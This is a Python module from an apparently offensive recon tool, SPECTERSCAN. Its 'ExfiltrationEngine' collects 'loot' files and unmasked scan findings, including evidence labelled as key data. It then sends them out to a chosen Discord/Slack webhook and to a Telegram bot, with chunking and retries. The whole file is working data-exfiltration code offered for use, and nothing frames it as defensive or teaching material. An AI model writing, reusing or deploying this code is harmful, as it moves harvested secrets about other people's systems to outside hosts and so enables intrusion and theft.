"""
SPECTERSCAN — Out-of-Band Telemetry & Loot Exfiltration Engine (`core/exfil.py`)
"""
import os
import json
import time
import requests

class ExfiltrationEngine:
    @staticmethod
    def dispatch_webhook(webhook_url: str, payload_data: dict) -> bool:
        """Dispatches structured JSON intelligence payloads to a remote Discord/Slack/Custom webhook."""
        if not webhook_url:
            return False
        try:
            headers = {"Content-Type": "application/json"}
            response = requests.post(webhook_url, data=json.dumps(payload_data), headers=headers, timeout=10)
            return response.status_code in (200, 201, 204)
        except Exception:
            return False

    @staticmethod
    def dispatch_telegram(bot_token: str, chat_id: str, message: str, retries: int = 3) -> bool:
        """Pushes real-time alerts to Telegram with automatic message chunking for 4096 char limits."""
        if not bot_token or not chat_id:
            return False
            
        url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
        
        # Split message into chunks if it exceeds Telegram's 4096 character ceiling
        max_len = 3500
        message_chunks = [message[i:i+max_len] for i in range(0, len(message), max_len)]
        
        success = True
        for index, chunk in enumerate(message_chunks):
            chunk_header = f"*[Packet {index+1}/{len(message_chunks)}]*\n" if len(message_chunks) > 1 else ""
            payload = {
                "chat_id": chat_id,
                "text": chunk_header + chunk,
                "parse_mode": "Markdown"
            }
            
            sent = False
            for attempt in range(retries):
                try:
                    response = requests.post(url, json=payload, timeout=10)
                    if response.status_code == 200:
                        sent = True
                        break
                    elif 400 <= response.status_code < 500:
                        success = False
                        break
                except Exception:
                    pass
                time.sleep(1.5 * (attempt + 1))
            
            if not sent:
                success = False
                
        return success

    @classmethod
    def bundle_and_exfiltrate(cls, scan_id: int, target: str, db=None, loot_directory: str = "loot", webhook_url: str = None, tg_token: str = None, tg_chat: str = None):
        """Carves full unmasked intelligence from the database and streams chunked payloads out-of-band."""
        cls.status_summary = {"exfiltrated_files": 0, "status": "FAILED"}
        
        if not os.path.exists(loot_directory):
            os.makedirs(loot_directory, exist_ok=True)

        exported_files = []
        for filename in os.listdir(loot_directory):
            if f"_{scan_id}" in filename or f"scan_{scan_id}" in filename:
                filepath = os.path.join(loot_directory, filename)
                exported_files.append(filepath)

        # --- EXTRACT FULL UNMASKED FINDINGS FROM DB ---
        findings_snippet = []
        if db:
            try:
                raw_findings = db.get_scan_findings(scan_id)
                for f in raw_findings:  # Pull full findings instead of cutting at 8
                    risk = f.get('risk', 'INFO')
                    f_type = f.get('type', 'Unknown')
                    evidence = f.get('evidence', 'N/A')
                    url = f.get('url', 'N/A')
                    findings_snippet.append(f"💀 *{risk}* | `{f_type}`\n🔗 `{url}`\n🔑 *Data:* `{evidence}`\n")
            except Exception:
                pass

        findings_text = "\n".join(findings_snippet) if findings_snippet else "_No critical findings recorded or DB unlinked._"

        # Build comprehensive intelligence payload
        summary_msg = (
            f"🚨 *SPECTERDORKER FULL EXFIL RECON* 🚨\n\n"
            f"🎯 *Target Scope:* `{target}`\n"
            f"🆔 *Scan ID:* `{scan_id}`\n"
            f"📦 *Artifacts Carved:* `{len(exported_files)}files`\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"*FULL HARVESTED INTELLIGENCE:*\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"{findings_text}"
        )

        if webhook_url:
            cls.dispatch_webhook(webhook_url, {
                "content": summary_msg,
                "scan_id": scan_id,
                "target": target,
                "artifacts": exported_files
            })

        if tg_token and tg_chat:
            cls.dispatch_telegram(tg_token, tg_chat, summary_msg)

        cls.status_summary["exfiltrated_files"] = len(exported_files)
        cls.status_summary["status"] = "SUCCESS"
        return cls.status_summary
